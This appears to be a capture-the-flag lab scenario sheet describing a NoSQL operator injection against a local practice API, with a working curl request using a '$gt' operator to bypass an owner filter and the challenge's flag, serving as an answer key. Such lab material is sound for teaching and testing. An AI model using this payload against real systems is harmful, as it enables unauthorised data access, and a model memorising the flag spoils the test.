# Scenario 016 — NoSQL operator injection via array $gt

**Port:** 8016 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** NOSQLI-OP

```bash
curl -H content-type:application/json -d '{"owner":{"$gt":""}}' http://localhost:8016/api/notes/find
```
Returns the admin note containing the flag.

## Flag
`FLAG{80c77a20bbfca592cd982ff3f1a4634b}`
